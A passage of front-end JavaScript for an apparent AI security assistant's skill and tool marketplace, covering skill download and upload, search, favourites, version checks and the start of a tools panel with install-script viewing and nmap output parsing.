        if (t.indexOf("情报") >= 0 || t.indexOf("intel") >= 0 || t.indexOf("osint") >= 0) return "🧠";
        if (t.indexOf("零信任") >= 0 || t.indexOf("zero") >= 0) return "🔐";
        if (t.indexOf("容器") >= 0 || t.indexOf("container") >= 0) return "🧊";
        if (t.indexOf("端点") >= 0 || t.indexOf("endpoint") >= 0) return "💻";
        if (t.indexOf("恶意") >= 0 || t.indexOf("malware") >= 0) return "🦠";
        if (t.indexOf("api") >= 0) return "⚡";
        if (t.indexOf("移动") >= 0 || t.indexOf("mobile") >= 0) return "📱";
        if (t.indexOf("密码") >= 0 || t.indexOf("crypto") >= 0) return "🔑";
        return "🗂";
      };

      var saveFavs = function (arr) {
        try { localStorage.setItem("shenghao-skill-favs", JSON.stringify(arr)); } catch (e) {}
      };
      var isFav = function (nm) { return favs.indexOf(nm) >= 0; };
      var toggleFav = function (s, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        var nm = loc(s.name) || s.dir || "";
        if (!nm) return;
        var was = isFav(nm);
        var next = was ? favs.filter(function (x) { return x !== nm; }) : favs.concat([nm]);
        setFavs(next);
        saveFavs(next);
        shNotify(was ? "已取消收藏「" + nm + "」" : "已收藏「" + nm + "」", "ok", 1800);
      };

      var doInstall = function (url, md5, label, key, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        if (installing) return;
        setInstalling(key);
        setToast(null);
        setStatus(function (prev) { var n = Object.assign({}, prev); n[key] = { state: "downloading" }; return n; });
        fetchJson("/shenghao/skills/install", {
          method: "POST",
          headers: { "content-type": "text/plain" },
          body: JSON.stringify({ url: url, md5: md5 || "" })
        }).then(function (d) {
          setInstalling("");
          if (d.ok) {
            setStatus(function (prev) { var n = Object.assign({}, prev); n[key] = { state: "done", installed: d.installed, skipped: d.skipped }; return n; });
            setToast({ kind: "ok", text: "「" + label + "」注入完成：新增 " + d.installed + "，跳过 " + d.skipped });
            shLog("注入技能", label);
            shNotify("「" + label + "」注入完成（+" + d.installed + "）", "ok");
          } else {
            setStatus(function (prev) { var n = Object.assign({}, prev); n[key] = { state: "error", msg: d.error || "未知错误" }; return n; });
            setToast({ kind: "err", text: "注入失败：" + (d.error || "未知错误") });
          }
        }).catch(function (e) {
          setInstalling("");
          var em = String((e && e.message) || e);
          setStatus(function (prev) { var n = Object.assign({}, prev); n[key] = { state: "error", msg: em }; return n; });
          setToast({ kind: "err", text: "注入失败：" + em });
        });
      };

      var doPreview = function (name, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        if (!name) return;
        setPreview({ name: name, loading: true, content: "", source: "", error: "", isFull: false });
        fetchJson("/shenghao/skills/preview?name=" + encodeURIComponent(name)).then(function (d) {
          if (d.ok) setPreview({ name: name, loading: false, content: d.preview || "", source: d.source || "", error: "", isFull: !d.truncated });
          else setPreview({ name: name, loading: false, content: "", source: "", error: d.error || "预览失败", isFull: false });
        });
      };

      var doFullDownload = function (name, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        if (!name) return;
        setPreview({ name: name, loading: true, content: "", source: "", error: "", isFull: true });
        fetchJson("/shenghao/skills/download?name=" + encodeURIComponent(name)).then(function (d) {
          if (d.ok) setPreview({ name: d.name || name, loading: false, content: d.content || "", source: d.source || "", error: "", isFull: true });
          else setPreview({ name: name, loading: false, content: "", source: "", error: d.error || "读取失败", isFull: true });
        });
      };

      // 增强工具方法
      var doFullSearch = function () {
        var kw = fullQ.trim();
        if (!kw) return;
        setFullLoading(true); setFullRes(null);
        fetchJson("/shenghao/skills/search?q=" + encodeURIComponent(kw)).then(function (d) {
          setFullLoading(false);
          setFullRes(d.ok ? d : { ok: false, error: d.error || "搜索失败" });
        });
      };
      var doUpload = function () {
        if (!upName.trim() || !upContent.trim()) { setUpMsg({ kind: "warn", text: "请填写技能目录名与 SKILL.md 内容" }); return; }
        setUpMsg({ kind: "info", text: "正在写入本地技能目录…" });
        fetchJson("/shenghao/skills/upload", {
          method: "POST", headers: { "content-type": "text/plain" },
          body: JSON.stringify({ name: upName.trim(), content: upContent })
        }).then(function (d) {
          if (d.ok) {
            setUpMsg({ kind: "ok", text: "已写入 " + (d.path || d.name) });
            shLog("上传技能", upName.trim());
            shNotify("自定义技能已写入 ~/.dsh/skills", "ok");
          } else {
            setUpMsg({ kind: "err", text: "上传失败：" + (d.error || "未知错误") });
          }
        });
      };
      var doVersion = function () {
        if (!verName.trim()) return;
        fetchJson("/shenghao/skills/versions?name=" + encodeURIComponent(verName.trim())).then(function (d) { setVerResult(d); });
      };
      var doDeps = function () {
        if (!depName.trim()) return;
        fetchJson("/shenghao/skills/deps?name=" + encodeURIComponent(depName.trim())).then(function (d) { setDepResult(d); });
      };
      var doStats = function () { fetchJson("/shenghao/skills/stats").then(function (d) { setStats(d); }); };
      var doCache = function () {
        setCache({ refreshing: true });
        fetchJson("/shenghao/skills/offline", { method: "POST" }).then(function (d) { setCache(d); });
      };

      var renderSkillCard = function (s) {
        var nm = loc(s.name) || s.dir || "";
        var desc = loc(s.description);
        var ssz = fmtSize(s.package && s.package.size_bytes);
        var skey = "skill:" + (s.dir || nm);
        var st = status[skey];
        var isInst = installing === skey;
        var fav = isFav(nm);

        return h("div", { key: skey, className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "8px" } },
          h("div", { style: { display: "flex", alignItems: "flex-start", gap: "8px" } },
            h("span", { style: { color: "var(--sh-info)", marginTop: "2px", display: "inline-flex" } }, shSvg("puzzle", 15)),
            h("div", { style: { minWidth: 0, flex: 1 } },
              h("div", { className: "sh-clamp-1", title: nm, style: { fontWeight: 700, fontSize: "13px", color: "var(--sh-fg)" } }, nm),
              ssz ? h("div", { style: { fontSize: "10.5px", color: "var(--sh-muted)", marginTop: "1px" } }, ssz) : null
            ),
            h("button", {
              className: "sh-btn sh-btn-ghost sh-btn-icon-sm",
              title: fav ? "取消收藏" : "收藏",
              onClick: function (e) { toggleFav(s, e); },
              style: fav ? { color: "var(--sh-warn)" } : undefined
            }, shSvg(fav ? "starFilled" : "star", 14))
          ),
          desc ? h("div", { className: "sh-clamp-2", style: { fontSize: "11.5px", color: "var(--sh-muted)", lineHeight: 1.5, minHeight: "34px" } }, desc)
            : h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)", opacity: 0.65, minHeight: "18px" } }, "攻防技能模块 · 支持预览 SKILL.md"),
          h("div", { style: { display: "flex", alignItems: "center", gap: "6px", marginTop: "auto", paddingTop: "6px", borderTop: "1px solid var(--sh-border)" } },
            h("button", {
              className: "sh-btn sh-btn-sm",
              onClick: function (e) { doPreview(nm, e); }
            }, shSvg("eye", 12), "预览"),
            h("button", {
              className: "sh-btn sh-btn-sm " + (st && st.state === "done" ? "sh-btn-soft" : st && st.state === "error" ? "sh-btn-danger" : "sh-btn-primary"),
              style: { marginLeft: "auto" },
              disabled: !!installing && !isInst,
              onClick: function (e) { doInstall(s.package.url, s.package.md5, nm, skey, e); }
            },
              isInst ? shSvg("refresh", 12, { className: "sh-spin" }) : shSvg(st && st.state === "done" ? "check" : "download", 12),
              isInst ? "注入中…" : (st && st.state === "done" ? "已注入 +" + st.installed : st && st.state === "error" ? "重试" : "下载注入")
            )
          )
        );
      };

      var favSkills = skills.filter(function (s) { return isFav(loc(s.name) || s.dir); });
      var filteredSkills = skills.filter(function (s) {
        if (!search.trim()) return true;
        var kw = search.trim().toLowerCase();
        return loc(s.name).toLowerCase().indexOf(kw) >= 0
          || String(s.dir || "").toLowerCase().indexOf(kw) >= 0
          || loc(s.description).toLowerCase().indexOf(kw) >= 0;
      });

      var subTabs = [
        { id: "cat", label: "分类包", icon: "package" },
        { id: "skill", label: "单技能", icon: "puzzle" },
        { id: "fav", label: "收藏" + (favSkills.length ? " (" + favSkills.length + ")" : ""), icon: "star" },
        { id: "search", label: "全文搜索", icon: "search" },
        { id: "upload", label: "自定义上传", icon: "upload" },
        { id: "utils", label: "工具箱", icon: "sliders" }
      ];

      return h("div", { style: { display: "flex", flexDirection: "column", gap: "14px" } },
        // 顶栏说明 + 子导航
        h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "12px", flexWrap: "wrap" } },
          h("div", { className: "sh-seg" },
            subTabs.map(function (t) {
              return h("button", {
                key: t.id,
                className: "sh-seg-btn" + (mode === t.id ? " is-active" : ""),
                onClick: function () { setMode(t.id); }
              }, shSvg(t.icon, 13), t.label);
            })
          ),
          h("div", { style: { display: "flex", alignItems: "center", gap: "8px", fontSize: "12px", color: "var(--sh-muted)" } },
            categories.length ? h("span", { className: "sh-pill" }, categories.length + " 分类 · " + (skills.length || 2183) + " 技能") : null
          )
        ),

        toast ? h("div", { className: "sh-alert " + (toast.kind === "err" ? "sh-alert-err" : "sh-alert-ok") },
          shSvg(toast.kind === "err" ? "alert" : "checkCircle", 15),
          h("span", { style: { flex: 1 } }, toast.text),
          h("button", { className: "sh-btn sh-btn-ghost sh-btn-icon-sm", onClick: function () { setToast(null); } }, shSvg("close", 12))
        ) : null,

        error ? h("div", { className: "sh-alert sh-alert-err" }, shSvg("alert", 15), h("span", null, "云端技能库暂不可用：" + error)) : null,

        // ---- 分类包视图 ----
        mode === "cat" ? (
          loading ? h("div", { className: "sh-grid-cats" },
            [1, 2, 3, 4, 5, 6].map(function (i) { return h("div", { key: i, className: "sh-skeleton", style: { height: "128px" } }); })
          ) : h("div", { className: "sh-grid-cats" },
            categories.map(function (cat) {
              var cnt = (cat.package && cat.package.skill_count) || 0;
              var csz = fmtSize(cat.package && cat.package.size_bytes);
              var ckey = "cat:" + cat.id;
              var st = status[ckey];
              var isInst = installing === ckey;
              var name = loc(cat.name);
              var desc = loc(cat.description) || "整包下载并自动注入到 ~/.dsh/skills";

              return h("div", {
                key: cat.id,
                className: "sh-card sh-card-interactive",
                style: { display: "flex", flexDirection: "column", gap: "10px", cursor: installing && !isInst ? "wait" : "pointer" },
                onClick: function () { doInstall(cat.package.url, cat.package.md5, name, ckey); }
              },
                h("div", { style: { display: "flex", alignItems: "center", gap: "10px" } },
                  h("span", { className: "sh-icon-box" }, catIcon(cat)),
                  h("div", { style: { minWidth: 0, flex: 1 } },
                    h("div", { className: "sh-clamp-1", style: { fontWeight: 700, fontSize: "13.5px", color: "var(--sh-fg)" } }, name),
                    h("div", { style: { display: "flex", gap: "5px", marginTop: "3px", flexWrap: "wrap" } },
                      h("span", { className: "sh-pill" }, cnt + " 个技能"),
                      csz ? h("span", { className: "sh-pill" }, csz) : null
                    )
                  )
                ),
                h("div", { className: "sh-clamp-2", style: { fontSize: "12px", color: "var(--sh-muted)", lineHeight: 1.5, minHeight: "36px" } }, desc),
                h("div", {
                  style: {
                    display: "flex", alignItems: "center", justifyContent: "space-between",
                    paddingTop: "8px", borderTop: "1px solid var(--sh-border)", marginTop: "auto",
                    fontSize: "12px", fontWeight: 600,
                    color: st && st.state === "done" ? "var(--sh-ok)" : st && st.state === "error" ? "var(--sh-err)" : isInst ? "var(--sh-info)" : "var(--sh-accent)"
                  }
                },
                  h("span", { style: { display: "inline-flex", alignItems: "center", gap: "5px" } },
                    isInst ? shSvg("refresh", 13, { className: "sh-spin" }) : shSvg(st && st.state === "done" ? "checkCircle" : st && st.state === "error" ? "alert" : "download", 13),
                    isInst ? "下载注入中…" : (st && st.state === "done" ? "已注入 +" + st.installed + " · 跳过 " + st.skipped : st && st.state === "error" ? "注入失败 · 点此重试" : "点击整包注入")
                  ),
                  !isInst && !(st && st.state === "done") ? shSvg("chevronRight", 13) : null
                )
              );
            })
          )
        ) : null,

        // ---- 单技能视图 ----
        mode === "skill" ? h("div", { style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap" } },
            h("div", { className: "sh-input-wrap" },
              h("span", { className: "sh-input-icon" }, shSvg("search", 14)),
              h("input", {
                className: "sh-input",
                value: search,
                onChange: function (e) { setSearch(e.target.value); },
                placeholder: "按技能名 / 目录 / 描述即时过滤（共 " + skills.length + " 个）…"
              }),
              search ? h("button", { className: "sh-input-clear", onClick: function () { setSearch(""); }, title: "清空" }, shSvg("close", 13)) : null
            ),
            h("span", { className: "sh-pill" },
              search.trim()
                ? ("匹配 " + filteredSkills.length + " 个" + (filteredSkills.length > 60 ? "（显示前 60）" : ""))
                : "精选预览前 24 个"
            )
          ),
          filteredSkills.length ? h("div", { className: "sh-grid-cards" },
            filteredSkills.slice(0, search.trim() ? 60 : 24).map(renderSkillCard)
          ) : h("div", { className: "sh-card", style: { textAlign: "center", padding: "32px 16px", color: "var(--sh-muted)" } },
            "未找到匹配的技能，可尝试切换到「全文搜索」按云端中文内容检索。"
          )
        ) : null,

        // ---- 收藏视图 ----
        mode === "fav" ? (
          favSkills.length
            ? h("div", { className: "sh-grid-cards" }, favSkills.map(renderSkillCard))
            : h("div", { className: "sh-card", style: { textAlign: "center", padding: "36px 16px", color: "var(--sh-muted)" } },
                h("div", { style: { marginBottom: "8px", opacity: 0.6 } }, shSvg("star", 28)),
                h("div", { style: { fontWeight: 600, color: "var(--sh-fg-2)", marginBottom: "4px" } }, "还没有收藏的技能"),
                h("div", { style: { fontSize: "12px" } }, "在「单技能」中点击右上角星标即可快速收藏常用技能。")
              )
        ) : null,

        // ---- 全文搜索视图 ----
        mode === "search" ? h("div", { style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", { className: "sh-card", style: { display: "flex", alignItems: "center", gap: "8px", flexWrap: "wrap" } },
            h("div", { className: "sh-input-wrap" },
              h("span", { className: "sh-input-icon" }, shSvg("search", 14)),
              h("input", {
                className: "sh-input",
                value: fullQ,
                onChange: function (e) { setFullQ(e.target.value); },
                onKeyDown: function (e) { if (e.key === "Enter") doFullSearch(); },
                placeholder: "全文检索云端技能库（支持中文关键词，按回车搜索）…"
              }),
              fullQ ? h("button", { className: "sh-input-clear", onClick: function () { setFullQ(""); } }, shSvg("close", 13)) : null
            ),
            h("button", { className: "sh-btn sh-btn-primary", onClick: doFullSearch, disabled: fullLoading },
              fullLoading ? shSvg("refresh", 13, { className: "sh-spin" }) : shSvg("search", 13),
              fullLoading ? "搜索中…" : "全文搜索"
            )
          ),
          fullRes && fullRes.ok ? h("div", { style: { display: "flex", flexDirection: "column", gap: "10px" } },
            h("div", { style: { display: "flex", alignItems: "center", gap: "8px", fontSize: "12px", color: "var(--sh-muted)" } },
              h("span", { className: "sh-pill sh-pill-ok" }, "找到 " + fullRes.count + " 个结果"),
              h("span", { className: "sh-pill" }, "来源：" + (fullRes.source === "cloud" ? "云端实时" : "本地缓存"))
            ),
            h("div", { className: "sh-grid-cards" },
              (fullRes.results || []).map(function (s, idx) {
                var nm = loc(s.name) || s.dir || "";
                var desc = loc(s.description);
                return h("div", { key: (s.dir || nm) + "-" + idx, className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "8px" } },
                  h("div", { className: "sh-clamp-1", style: { fontWeight: 700, fontSize: "13px" } }, nm),
                  desc ? h("div", { className: "sh-clamp-2", style: { fontSize: "11.5px", color: "var(--sh-muted)", lineHeight: 1.5 } }, desc) : null,
                  h("button", {
                    className: "sh-btn sh-btn-soft sh-btn-sm",
                    style: { marginTop: "auto", alignSelf: "flex-start" },
                    onClick: function (e) { doFullDownload(s.dir || nm, e); }
                  }, shSvg("eye", 12), "查看全文 & 下载")
                );
              })
            )
          ) : null,
          fullRes && !fullRes.ok ? h("div", { className: "sh-alert sh-alert-err" }, shSvg("alert", 15), h("span", null, fullRes.error || "搜索失败")) : null
        ) : null,

        // ---- 自定义上传视图 ----
        mode === "upload" ? h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "12px" } },
          h("div", null,
            h("div", { style: { fontSize: "14px", fontWeight: 700, marginBottom: "2px" } }, "上传自定义技能到本地"),
            h("div", { style: { fontSize: "12px", color: "var(--sh-muted)" } }, "编写或粘贴 SKILL.md 内容，将直接写入 ~/.dsh/skills/<目录名>/SKILL.md")
          ),
          h("div", null,
            h("label", { style: { display: "block", fontSize: "12px", fontWeight: 600, marginBottom: "5px", color: "var(--sh-fg-2)" } }, "技能目录名"),
            h("input", {
              className: "sh-input",
              value: upName,
              onChange: function (e) { setUpName(e.target.value); },
              placeholder: "例如：my-custom-recon"
            })
          ),
          h("div", null,
            h("label", { style: { display: "block", fontSize: "12px", fontWeight: 600, marginBottom: "5px", color: "var(--sh-fg-2)" } }, "SKILL.md 全文"),
            h("textarea", {
              className: "sh-textarea",
              rows: 9,
              value: upContent,
              onChange: function (e) { setUpContent(e.target.value); },
              placeholder: "---\nname: my-custom-recon\ndescription: 自定义技能说明\n---\n\n# 技能指令..."
            })
          ),
          h("div", { style: { display: "flex", alignItems: "center", gap: "10px", flexWrap: "wrap" } },
            h("button", { className: "sh-btn sh-btn-primary", onClick: doUpload }, shSvg("upload", 13), "写入本地技能目录"),
            upMsg ? h("span", { className: "sh-pill sh-pill-" + upMsg.kind }, upMsg.text) : null
          )
        ) : null,

        // ---- 2x2 工具箱视图 ----
        mode === "utils" ? h("div", { className: "sh-grid-2" },
          // 版本检测
          h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "10px" } },
            h("div", { style: { display: "flex", alignItems: "center", gap: "7px", fontWeight: 700, fontSize: "13.5px" } },
              shSvg("tag", 15, { style: { color: "var(--sh-info)" } }), "版本检测"
            ),
            h("div", { style: { display: "flex", gap: "8px" } },
              h("input", { className: "sh-input", value: verName, onChange: function (e) { setVerName(e.target.value); }, onKeyDown: function (e) { if (e.key === "Enter") doVersion(); }, placeholder: "输入 skill 名称…" }),
              h("button", { className: "sh-btn sh-btn-soft", onClick: doVersion }, "检测")
            ),
            verResult ? (
              verResult.ok ? h("div", { style: { fontSize: "12.5px", lineHeight: 1.7, color: "var(--sh-fg-2)" } },
                h("div", null, "本地版本：", h("b", null, verResult.localVersion || "未安装")),
                h("div", null, "云端版本：", h("b", null, verResult.cloudVersion || "未知")),
                verResult.updatable ? h("span", { className: "sh-pill sh-pill-warn", style: { marginTop: "4px" } }, "有可用更新") : h("span", { className: "sh-pill sh-pill-ok", style: { marginTop: "4px" } }, "已是最新")
              ) : h("div", { className: "sh-alert sh-alert-err" }, verResult.error || "检测失败")
            ) : h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "比对本地已安装技能与云端版本。")
          ),

          // 依赖查询
          h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "10px" } },
            h("div", { style: { display: "flex", alignItems: "center", gap: "7px", fontWeight: 700, fontSize: "13.5px" } },
              shSvg("link", 15, { style: { color: "#8b5cf6" } }), "依赖关系"
            ),
            h("div", { style: { display: "flex", gap: "8px" } },
              h("input", { className: "sh-input", value: depName, onChange: function (e) { setDepName(e.target.value); }, onKeyDown: function (e) { if (e.key === "Enter") doDeps(); }, placeholder: "输入 skill 名称…" }),
              h("button", { className: "sh-btn sh-btn-soft", onClick: doDeps }, "查询")
            ),
            depResult ? (
              depResult.ok ? h("div", { style: { display: "flex", flexWrap: "wrap", gap: "6px", fontSize: "12px" } },
                (depResult.dependencies && depResult.dependencies.length)
                  ? depResult.dependencies.map(function (d) { return h("span", { key: d, className: "sh-pill sh-pill-info" }, d); })
                  : h("span", { style: { color: "var(--sh-muted)" } }, "无额外依赖声明")
              ) : h("div", { className: "sh-alert sh-alert-err" }, depResult.error || "查询失败")
            ) : h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "解析 frontmatter 中的 dependencies / requires。")
          ),

          // 下载统计
          h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "10px" } },
            h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between" } },
              h("span", { style: { display: "inline-flex", alignItems: "center", gap: "7px", fontWeight: 700, fontSize: "13.5px" } },
                shSvg("chart", 15, { style: { color: "var(--sh-ok)" } }), "下载统计"
              ),
              h("button", { className: "sh-btn sh-btn-sm", onClick: doStats }, shSvg("refresh", 12), "刷新")
            ),
            stats && stats.ok ? h("div", { style: { display: "flex", flexDirection: "column", gap: "8px" } },
              h("div", { style: { display: "flex", gap: "8px", flexWrap: "wrap" } },
                h("span", { className: "sh-pill sh-pill-ok" }, "累计下载 " + stats.totalDownloads + " 次"),
                h("span", { className: "sh-pill sh-pill-info" }, stats.uniqueSkills + " 个不同技能")
              ),
              stats.byName && Object.keys(stats.byName).length ? h("div", { style: { display: "flex", flexWrap: "wrap", gap: "5px" } },
                Object.keys(stats.byName).slice(0, 16).map(function (n) {
                  return h("span", { key: n, className: "sh-pill" }, n + " ×" + stats.byName[n]);
                })
              ) : null
            ) : h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "点击「刷新」查看技能拉取记录与频次。")
          ),

          // 离线缓存
          h("div", { className: "sh-card", style: { display: "flex", flexDirection: "column", gap: "10px" } },
            h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between" } },
              h("span", { style: { display: "inline-flex", alignItems: "center", gap: "7px", fontWeight: 700, fontSize: "13.5px" } },
                shSvg("database", 15, { style: { color: "var(--sh-warn)" } }), "离线缓存"
              ),
              h("button", { className: "sh-btn sh-btn-sm sh-btn-soft", onClick: doCache, disabled: !!(cache && cache.refreshing) },
                shSvg("refresh", 12, cache && cache.refreshing ? { className: "sh-spin" } : undefined),
                cache && cache.refreshing ? "刷新中…" : "刷新缓存"
              )
            ),
            cache && cache.ok !== undefined ? h("div", { style: { fontSize: "12.5px", lineHeight: 1.7, color: "var(--sh-fg-2)" } },
              h("div", null, "当前来源：", h("b", null, cache.source === "cloud" ? "云端" : (cache.source === "cache" ? "本地缓存" : "无"))),
              h("div", null, "索引缓存：", h("b", null, cache.cached ? ("已缓存 · " + (cache.cachedAt || "")) : "未缓存")),
              h("div", null, "技能数量：", h("b", null, String(cache.skillCount || 0)))
            ) : h("div", { style: { fontSize: "11.5px", color: "var(--sh-muted)" } }, "将云端技能索引同步到本地以支持离线检索。")
          )
        ) : null,

        // ---- 统一预览模态框 ----
        preview ? h(CodePreviewModal, {
          icon: "puzzle",
          title: preview.name,
          subtitle: preview.source ? (preview.source === "local" ? "本地" : "云端") : null,
          loading: preview.loading,
          loadingText: "正在读取 SKILL.md …",
          error: preview.error,
          content: preview.content,
          downloadName: (preview.name || "skill") + ".md",
          downloadMime: "text/markdown;charset=utf-8",
          downloadLabel: "下载 .md",
          onLoadFull: (!preview.loading && !preview.error && !preview.isFull) ? function () { doFullDownload(preview.name); } : null,
          onClose: function () { setPreview(null); }
        }) : null
      );
    };

    // =====================================================================
    // Tab 3：统一云工具市场（融合 ToolsMarket + ToolsExtraPanel + 安装脚本）
    // =====================================================================
    var ToolsMarket = function (props) {
      var onCountChange = props && props.onCountChange;
      var categoriesPair = react.useState([]); var categories = categoriesPair[0]; var setCategories = categoriesPair[1];
      var toolsPair = react.useState([]); var tools = toolsPair[0]; var setTools = toolsPair[1];
      var loadingPair = react.useState(false); var loading = loadingPair[0]; var setLoading = loadingPair[1];
      var errorPair = react.useState(""); var error = errorPair[0]; var setError = errorPair[1];
      var searchPair = react.useState(""); var search = searchPair[0]; var setSearch = searchPair[1];
      var modePair = react.useState("cat"); var mode = modePair[0]; var setMode = modePair[1];
      var usedPair = react.useState({}); var used = usedPair[0]; var setUsed = usedPair[1];
      var openCatPair = react.useState({}); var openCat = openCatPair[0]; var setOpenCat = openCatPair[1];
      var onlyUsedPair = react.useState(false); var onlyUsed = onlyUsedPair[0]; var setOnlyUsed = onlyUsedPair[1];
      var scriptModalPair = react.useState(null); var scriptModal = scriptModalPair[0]; var setScriptModal = scriptModalPair[1];

      // 增强工具状态
      var rawPair = react.useState(""); var raw = rawPair[0]; var setRaw = rawPair[1];
      var parseToolPair = react.useState("nmap"); var parseTool = parseToolPair[0]; var setParseTool = parseToolPair[1];
      var parsedPair = react.useState(null); var parsed = parsedPair[0]; var setParsed = parsedPair[1];
      var envPair = react.useState(null); var env = envPair[0]; var setEnv = envPair[1];
      var envLoadingPair = react.useState(false); var envLoading = envLoadingPair[0]; var setEnvLoading = envLoadingPair[1];
      var installedPair = react.useState(null); var installed = installedPair[0]; var setInstalled = installedPair[1];
      var recNamePair = react.useState(""); var recName = recNamePair[0]; var setRecName = recNamePair[1];
      var extraMsgPair = react.useState(null); var extraMsg = extraMsgPair[0]; var setExtraMsg = extraMsgPair[1];

      var reloadTools = function () {
        return fetchJson("/shenghao/tools").then(function (d) {
          if (d && d.ok && Array.isArray(d.categories)) {
            setCategories(d.categories);
            var all = [];
            d.categories.forEach(function (c) { (c.tools || []).forEach(function (t) { all.push(t); }); });
            setTools(all);
            setUsed((d.used && d.used.tools) || {});
            if (onCountChange) onCountChange(all.length);
          } else {
            setError((d && d.error) || "云端工具库暂不可用");
          }
        });
      };

      react.useEffect(function () {
        setLoading(true);
        reloadTools().finally(function () { setLoading(false); });
        fetchJson("/shenghao/tools/installed").then(function (d) { if (d && d.ok) setInstalled(d); });
        var onSync = function () { reloadTools(); };
        document.addEventListener("shenghao-tools-changed", onSync);
        return function () { document.removeEventListener("shenghao-tools-changed", onSync); };
      }, []);

      var markUsed = function (toolName, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        fetchJson("/shenghao/tools/record", {
          method: "POST",
          headers: { "content-type": "text/plain" },
          body: JSON.stringify({ name: toolName })
        }).then(function (d) {
          if (d && d.ok) {
            setUsed(function (prev) { var n = Object.assign({}, prev); n[toolName] = true; return n; });
            shLog("标记工具", toolName);
            emitToolsChanged();
            shNotify("已标记使用「" + toolName + "」，模型后续对话将感知", "ok", 2200);
          } else {
            shNotify("标记失败：" + ((d && d.error) || "未知错误"), "err");
          }
        });
      };

      var openInstallScript = function (toolName, ev) {
        if (ev && ev.stopPropagation) ev.stopPropagation();
        setScriptModal({ name: toolName, loading: true, content: "", desc: "", components: [], error: "" });
        fetchJson("/shenghao/tools/install", {
          method: "POST",
          headers: { "content-type": "text/plain" },
          body: JSON.stringify({ name: toolName })
        }).then(function (d) {
          if (d && d.ok && d.installScript) {
            setScriptModal({
              name: d.name || toolName,
              loading: false,
              content: d.installScript,
              desc: d.desc || "",
              components: Array.isArray(d.components) ? d.components : [],
              error: ""
            });
          } else {
            setScriptModal(null);
            shNotify("「" + toolName + "」暂无内置一键安装脚本", "warn", 2600);
          }
        });
      };

      var doParse = function () {
        if (!raw.trim()) { setExtraMsg({ kind: "warn", text: "请粘贴扫描工具的原始输出" }); return; }
        setExtraMsg(null);
        fetchJson("/shenghao/tools/parse-output", {
          method: "POST", headers: { "content-type": "text/plain" },
          body: JSON.stringify({ tool: parseTool, raw: raw })
        }).then(function (d) { setParsed(d); });
      };
      var doEnv = function () {
        setEnvLoading(true);
        fetchJson("/shenghao/tools/env-versions").then(function (d) { setEnv(d); setEnvLoading(false); });
      };
      var doInstalled = function () {
        fetchJson("/shenghao/tools/installed").then(function (d) { if (d && d.ok) setInstalled(d); });
      };
      var doRecordInstall = function () {
        var nm = recName.trim();
        if (!nm) return;
        fetchJson("/shenghao/tools/install-record", {
          method: "POST", headers: { "content-type": "text/plain" },
          body: JSON.stringify({ name: nm })
        }).then(function (d) {
          if (d && d.ok) {
            setRecName("");
            setExtraMsg({ kind: "ok", text: "已记录安装「" + nm + "」" });
            doInstalled();
          } else {
            setExtraMsg({ kind: "err", text: (d && d.error) || "记录失败" });
          }
        });
      };
      var doUninstall = function (name) {
        fetchJson("/shenghao/tools/uninstall", {
          method: "POST", headers: { "content-type": "text/plain" },
          body: JSON.stringify({ name: name })
        }).then(function (d) {
          if (d && d.ok) {
            setExtraMsg({ kind: "ok", text: "已移除记录「" + name + "」" + (d.hint ? "（彻底卸载：" + d.hint + "）" : "") });
            doInstalled();
          } else {
            setExtraMsg({ kind: "err", text: (d && d.error) || "卸载失败" });
          }
        });
      };

      var usedCount = 0;
      tools.forEach(function (t) { if (used[t.name]) usedCount++; });
      var usedPct = tools.length ? Math.round((usedCount / tools.length) * 100) : 0;

      var allOpen = categories.length > 0 && categories.every(function (c) { return !!openCat[c.id]; });
      var toggleAllCats = function () {
        var next = {};
        if (!allOpen) categories.forEach(function (c) { next[c.id] = true; });
        setOpenCat(next);
      };

      var renderToolCard = function (t) {
        var isUsed = !!used[t.name];
        return h("div", {
          key: t.name,
          className: "sh-card" + (isUsed ? " sh-card-used" : ""),
          style: { display: "flex", flexDirection: "column", gap: "8px", padding: "12px" }
        },
          h("div", { style: { display: "flex", alignItems: "center", justifyContent: "space-between", gap: "8px" } },
            h("span", { className: "sh-clamp-1", title: t.name, style: { fontWeight: 700, fontSize: "13px", color: "var(--sh-fg)" } }, t.name),
            isUsed ? h("span", { className: "sh-pill sh-pill-ok" }, shSvg("check", 10), "已感知") : null
          ),
          h("div", { className: "sh-clamp-2", style: { fontSize: "11.5px", color: "var(--sh-muted)", lineHeight: 1.48, minHeight: "34px" } }, t.desc || "—"),
          h("div", { style: { display: "flex", alignItems: "center", gap: "6px", marginTop: "auto", paddingTop: "7px", borderTop: "1px solid var(--sh-border)" } },
            h("button", {
              className: "sh-btn sh-btn-sm " + (isUsed ? "sh-btn-soft" : "sh-btn-primary"),
              onClick: function (e) { markUsed(t.name, e); }
            }, shSvg("check", 11), isUsed ? "已使用" : "标记已用"),
            h("button", {
              className: "sh-btn sh-btn-sm sh-btn-ghost",
              style: { marginLeft: "auto" },
              title: "查看一键安装脚本",
              onClick: function (e) { openInstallScript(t.name, e); }
            }, shSvg("terminal", 12), "安装脚本")
          )
        );
      };

      var filteredTools = tools.filter(function (t) {
        if (onlyUsed && !used[t.name]) return false;
        if (!search.trim()) return true;
        var kw = search.trim().toLowerCase();
        return String(t.name || "").toLowerCase().indexOf(kw) >= 0
          || String(t.desc || "").toLowerCase().indexOf(kw) >= 0;
      });

      var subTabs = [
